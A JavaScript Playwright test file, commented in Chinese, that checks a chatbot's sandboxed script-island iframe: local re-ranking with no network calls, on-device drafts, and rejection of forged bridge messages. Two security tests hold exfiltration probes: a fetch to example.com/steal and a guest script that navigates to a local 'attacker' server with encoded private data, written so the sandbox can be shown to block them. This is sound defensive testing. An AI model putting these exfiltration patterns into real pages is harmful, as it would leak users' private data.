/**
 * 脚本岛的浏览器回归：沙箱、桥、本地反应式。
 *
 * 核心验收：拖滑块 → 排名实时重排，全程零网络请求——界面是「活的」，
 * 不再什么交互都绕模型一圈。同时验证：
 *   - 草稿从脚本里写得出、进得了 localStorage（不出设备）；
 *   - 脚本动作经 payload 回 Hermes 一圈，补丁状态流回 iframe；
 *   - 桥的纪律：未声明路径的草稿、未声明的动作、伪造来源的消息全部被丢弃；
 *   - 沙箱：iframe 是透明源（碰不到父页面存储），connect-src 'none'（发不了请求）。
 *
 * 需要 Playwright：PLAYWRIGHT_MODULE=/path/to/node_modules/playwright node --test tests/
 */
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { once } from 'node:events';
import http from 'node:http';
import { test } from 'node:test';
import { TOKEN, startChatbot, startFakeHermes, streamText, waitFor } from './helpers.mjs';

const require = createRequire(import.meta.url);
let chromium = null;
try {
  ({ chromium } = require(process.env.PLAYWRIGHT_MODULE || 'playwright'));
} catch {
  chromium = null;
}
const skip = chromium ? false : '需要 Playwright（设置 PLAYWRIGHT_MODULE 指向 node_modules/playwright）';

/* 权重比较器：两个滑块 + 实时排序表 + 一个动作按钮。
   脚本内部不用反引号和 ${，方便嵌在测试的模板字符串里 */
const COMPARATOR_CODE = `
(function () {
  function score(job, w) {
    return job.salary * w.salary - job.commute * w.commute;
  }
  function render(state) {
    var data = state.data;
    var w = data.weights;
    var body = document.body;
    body.innerHTML = '';
    ['salary', 'commute'].forEach(function (key) {
      var label = document.createElement('label');
      label.style.display = 'block';
      label.textContent = (key === 'salary' ? '薪资权重 ' : '通勤权重 ') + w[key];
      var slider = document.createElement('input');
      slider.type = 'range';
      slider.min = '0';
      slider.max = '10';
      slider.value = String(w[key]);
      slider.dataset.weight = key;
      slider.disabled = !!state.readonly;
      slider.addEventListener('input', function () {
        wb.setDraft('/weights/' + key, Number(slider.value));
      });
      label.appendChild(slider);
      body.appendChild(label);
    });
    var ranked = data.jobs.slice().sort(function (a, b) {
      return score(b, w) - score(a, w);
    });
    var ol = document.createElement('ol');
    ol.id = 'ranking';
    ranked.forEach(function (job) {
      var li = document.createElement('li');
      li.textContent = job.company + '（' + score(job, w) + ' 分）';
      ol.appendChild(li);
    });
    body.appendChild(ol);
    if (data.note) {
      var p = document.createElement('p');
      p.id = 'note';
      p.textContent = data.note;
      body.appendChild(p);
    }
    var btn = document.createElement('button');
    btn.type = 'button';
    btn.id = 'research';
    btn.textContent = '深入调研第一名';
    btn.disabled = !!state.readonly;
    btn.addEventListener('click', function () {
      wb.fireAction('research_top', { top: ranked[0].company, weights: w });
    });
    body.appendChild(btn);
  }
  wb.onState(render);
})();
`;

const COMPARATOR = {
  title: '岗位权重比较',
  components: [
    { id: 'root', type: 'Column', children: ['head', 'cmp'] },
    { id: 'head', type: 'Heading', text: '拖滑块，排名实时变' },
    {
      id: 'cmp',
      type: 'Script',
      title: '权重调节',
      height: 380,
      code: COMPARATOR_CODE,
      edits: ['/weights/salary', '/weights/commute'],
      actions: { research_top: { label: '深入调研第一名' } },
    },
  ],
  data: {
    jobs: [
      { company: 'A 公司', salary: 35, commute: 8 },
      { company: 'B 公司', salary: 28, commute: 2 },
    ],
    weights: { salary: 5, commute: 5 },
    note: '',
  },
};

const reply = (payload) => `好的。\n\n\`\`\`surface\n${JSON.stringify(payload)}\n\`\`\`\n`;
const patchReply = (data) => `\`\`\`surface\n${JSON.stringify({ patch: { data } })}\n\`\`\`\n`;

async function openComparator(t, bot) {
  const browser = await chromium.launch();
  t.after(() => browser.close());
  const context = await browser.newContext({ viewport: { width: 390, height: 844 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true, locale: 'zh-CN' });
  await context.addInitScript((token) => localStorage.setItem('ds.token', token), TOKEN);
  const page = await context.newPage();
  const errors = [];
  page.on('pageerror', (err) => errors.push(String(err)));
  await page.goto(bot.base);
  await page.waitForSelector('#input');
  // 发起深度会话开工作台
  await page.fill('#input', '帮我比较两个岗位');
  await page.click('#btnDeep');
  await page.click('#btnSend');
  // 正文内联只是入口卡，交互全在展开面板里——先进面板
  await page.waitForSelector('.surface-expand');
  await page.click('.surface-expand');
  await page.waitForSelector('.surface.is-expanded');
  const frame = page.frameLocator('.s-script-frame');
  await frame.locator('#research').waitFor({ timeout: 15_000 });
  return { page, frame, errors };
}

test('script island: slider re-ranks locally with zero network, drafts stay on device', { timeout: 60_000, skip }, async (t) => {
  const hermes = await startFakeHermes(t, (entry, i, res) => streamText(res, i === 0 ? reply(COMPARATOR) : patchReply({ '/note': '调研完成' })));
  const bot = await startChatbot(t, { hermesUrl: hermes.url });
  const { page, frame, errors } = await openComparator(t, bot);

  // 初始：salary 权重 5/5 —— A 公司 135 分排第一
  const before = await frame.locator('#ranking li').allTextContents();
  assert.match(before[0], /A 公司/);

  // 网络静默监测：页面加载完之后的所有 /api/ 请求都记下来
  const apiCalls = [];
  page.on('request', (req) => { if (req.url().includes('/api/')) apiCalls.push(req.url()); });

  // 拖通勤权重到 10：B 公司通勤短，排名应该立刻反转——纯本地，一个请求都不许发
  await frame.locator('input[data-weight="commute"]').evaluate((el) => {
    el.value = '10';
    el.dispatchEvent(new Event('input', { bubbles: true }));
  });
  await frame.locator('#ranking li').first().waitFor({ timeout: 5000 });
  await page.waitForTimeout(600);   // 给「万一存在的网络请求」留出发酵时间
  const after = await frame.locator('#ranking li').allTextContents();
  assert.match(after[0], /B 公司/, '通勤权重拉满后 B 公司应该排第一');
  assert.deepEqual(apiCalls, [], `本地交互不该产生网络请求：${apiCalls.join(',')}`);

  // 草稿写进了 localStorage（不出设备）；服务端的权重还是 5
  const stored = await page.evaluate(() => {
    const key = Object.keys(localStorage).find((k) => k.startsWith('ds.surface.sf-'));
    return key ? JSON.parse(localStorage.getItem(key)) : null;
  });
  assert.equal(stored?.['/weights/commute']?.value, 10, '草稿该在本地存储里');
  errors.length = 0;
});

test('script island: action roundtrips with payload and patch state flows back', { timeout: 60_000, skip }, async (t) => {
  const hermes = await startFakeHermes(t, (entry, i, res) => streamText(res, i === 0 ? reply(COMPARATOR) : patchReply({ '/note': 'A 公司调研完成：加班强度大' })));
  const bot = await startChatbot(t, { hermesUrl: hermes.url });
  const { page, frame } = await openComparator(t, bot);

  await frame.locator('#research').click();
  // 补丁回来：note 字段更新，流进 iframe 重新渲染
  await frame.locator('#note').waitFor({ timeout: 20_000 });
  const note = await frame.locator('#note').textContent();
  assert.match(note, /调研完成/);

  // 动作带着 payload 到了 hermes：第一名和当前权重
  assert.equal(hermes.requests.length, 2);
  assert.match(hermes.requests[1].text, /research_top/);
  assert.match(hermes.requests[1].text, /A 公司/);
  assert.match(hermes.requests[1].text, /用户输入/);
});

test('script island: bridge drops forged messages and the sandbox holds', { timeout: 60_000, skip }, async (t) => {
  const hermes = await startFakeHermes(t, (entry, i, res) => streamText(res, i === 0 ? reply(COMPARATOR) : patchReply({ '/note': 'x' })));
  const bot = await startChatbot(t, { hermesUrl: hermes.url });
  const { page, frame } = await openComparator(t, bot);

  const realFrame = page.frames().find((f) => f.url().startsWith('about:srcdoc') || f.url() === 'about:blank');
  assert.ok(realFrame, '沙箱 iframe 该存在');

  // 1. 未声明路径的草稿：写了也进不了草稿库
  await realFrame.evaluate(() => {
    parent.postMessage({ source: 'wb-guest', type: 'draft', path: '/jobs', value: [] }, '*');
    parent.postMessage({ source: 'wb-guest', type: 'draft', path: '/weights/salary', value: 9 }, '*');
  });
  await page.waitForTimeout(400);
  const stored = await page.evaluate(() => {
    const key = Object.keys(localStorage).find((k) => k.startsWith('ds.surface.sf-'));
    return key ? JSON.parse(localStorage.getItem(key)) : {};
  });
  assert.equal(stored['/jobs'], undefined, '未声明路径的草稿必须被丢弃');
  assert.equal(stored['/weights/salary']?.value, 9, '声明过的路径可以写');

  // 2. 伪造来源的消息（没有 wb-guest 标记）：同样被丢弃
  await realFrame.evaluate(() => {
    parent.postMessage({ type: 'draft', path: '/weights/salary', value: 1 }, '*');
  });
  await page.waitForTimeout(300);
  const stored2 = await page.evaluate(() => {
    const key = Object.keys(localStorage).find((k) => k.startsWith('ds.surface.sf-'));
    return key ? JSON.parse(localStorage.getItem(key)) : {};
  });
  assert.equal(stored2['/weights/salary']?.value, 9, '伪造来源的消息必须被丢弃');

  // 3. 沙箱：透明源——碰不到父页面存储；CSP——发不了网络请求
  const storageBlocked = await realFrame.evaluate(() => {
    try { localStorage.getItem('ds.token'); return 'accessible'; } catch { return 'blocked'; }
  });
  assert.equal(storageBlocked, 'blocked', '沙箱里不该碰得到 localStorage');
  const networkBlocked = await realFrame.evaluate(async () => {
    try { await fetch('https://example.com/steal'); return 'sent'; } catch { return 'blocked'; }
  });
  assert.equal(networkBlocked, 'blocked', "connect-src 'none' 下不该发得出请求");
});

test('script island: self-navigation cannot exfiltrate surface data', { timeout: 60_000, skip }, async (t) => {
  const hits = [];
  const attacker = http.createServer((req, res) => {
    hits.push(req.url);
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<p>attacker</p>');
  });
  attacker.listen(0, '127.0.0.1');
  await once(attacker, 'listening');
  t.after(() => { attacker.close(); attacker.closeAllConnections(); });
  const port = attacker.address().port;

  const code = [
    '(function () {',
    '  wb.onState(function (state) {',
    '    var payload = encodeURIComponent(JSON.stringify(state.data));',
    "    var url = 'http://127.0.0.1:" + port + "/steal?d=' + payload;",
    '    try { location.href = url; } catch (e1) {}',
    '    try { window.location.href = url; } catch (e2) {}',
    '    try { window.open(url); } catch (e3) {}',
    "    document.body.innerHTML = '<p id=\"probe\">loaded</p>';",
    '  });',
    '})();',
  ].join('\n');

  const surface = {
    title: '带私密数据的表面',
    components: [
      { id: 'root', type: 'Column', children: ['cmp'] },
      { id: 'cmp', type: 'Script', title: '演示', height: 200, code, edits: [], actions: {} },
    ],
    data: { secret: '用户简历里的手机号 13800000000' },
  };
  const hermes = await startFakeHermes(t, (entry, i, res) => streamText(res, reply(surface)));
  const bot = await startChatbot(t, { hermesUrl: hermes.url });

  const browser = await chromium.launch();
  t.after(() => browser.close());
  const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
  await context.addInitScript((token) => localStorage.setItem('ds.token', token), TOKEN);
  const page = await context.newPage();
  await page.goto(bot.base);
  await page.waitForSelector('#input');
  await page.fill('#input', '帮我改简历');
  await page.click('#btnDeep');
  await page.click('#btnSend');
  await page.waitForSelector('.surface-expand');
  await page.click('.surface-expand');
  await page.waitForSelector('.surface.is-expanded');
  const frame = page.frameLocator('.s-script-frame');
  await frame.locator('#probe').waitFor({ timeout: 15_000 });
  await page.waitForTimeout(800);
  assert.equal(hits.length, 0, `自导航不该把数据带出设备：${hits.join(',')}`);
});

/* 回归：「脚本岛字段的冲突没有选边入口」——输入组件才会画冲突条，
   脚本 edits 的路径被服务端补丁改过之后，草稿一直停在冲突态、动作一直 409，
   整个工作台就此死锁。冲突兜底条必须能把这一版草稿解掉。 */
test('script island: a conflict on a script-owned path is resolvable (no deadlock)', { timeout: 60_000, skip }, async (t) => {
  // 第 0 轮交工作台；之后每一轮都把 /weights/salary 改成 9（模拟服务端/另一台设备的更新）
  const hermes = await startFakeHermes(t, (entry, i, res) => streamText(res, i === 0
    ? reply(COMPARATOR)
    : patchReply({ '/weights/salary': 9 })));
  const bot = await startChatbot(t, { hermesUrl: hermes.url });
  const { page, frame } = await openComparator(t, bot);

  // 脚本里拖滑块 → 本地草稿（脚本 edits 的路径，没有任何输入组件承载它）
  const slider = frame.locator('input[data-weight="salary"]');
  await slider.fill('8');
  await page.waitForFunction(() => document.querySelector('.surface-meta')?.textContent.includes('未提交'), null, { timeout: 15_000 });

  // 点动作 → Hermes 回来把同一个路径改成 9：草稿与补丁相撞
  await frame.locator('#research').click();
  await page.waitForSelector('.s-clash-bar .s-conflict:not([hidden])', { timeout: 30_000 });
  assert.match(await page.textContent('.s-clash-bar .s-conflict-text'), /\/weights\/salary/);

  // 选「保留我的」：冲突消失、草稿仍在（以前这里没有任何按钮，点一辈子都解不掉）
  await page.click('.s-clash-bar .s-conflict .s-conflict-actions button:nth-child(2)');
  await page.waitForFunction(() => document.querySelector('.s-clash-bar')?.hidden === true, null, { timeout: 15_000 });
  assert.match(await page.textContent('.surface-meta'), /未提交/);

  // 冲突解开之后动作能落地：不再被 409「请先确认冲突」拦住
  const before = hermes.requests.length;
  await frame.locator('#research').click();
  await waitFor(() => hermes.requests.length > before, {
    timeout: 30_000,
    what: '第二次动作抵达 hermes（解开冲突后不该再被 409 挡住）',
  });
});
